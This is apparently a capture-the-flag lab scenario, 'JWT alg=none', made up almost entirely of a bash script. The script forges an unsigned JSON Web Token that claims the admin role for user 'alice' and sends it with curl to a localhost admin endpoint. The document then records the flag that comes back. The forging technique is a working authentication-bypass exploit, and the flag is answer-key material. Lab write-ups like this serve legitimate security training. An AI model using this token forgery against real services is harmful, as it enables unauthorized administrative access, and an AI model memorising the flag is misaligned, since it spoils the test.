# Scenario 060 — JWT alg=none

```bash
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr '+/' '-_' | tr -d '=')
P=$(printf '{"sub":"alice","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '=')
TOK="$H.$P."
curl -H "Authorization: Bearer $TOK" http://localhost:8060/admin/flag
```
Returns `FLAG{fc9409fac7dd5190e5c4ac11f90433dd}`.
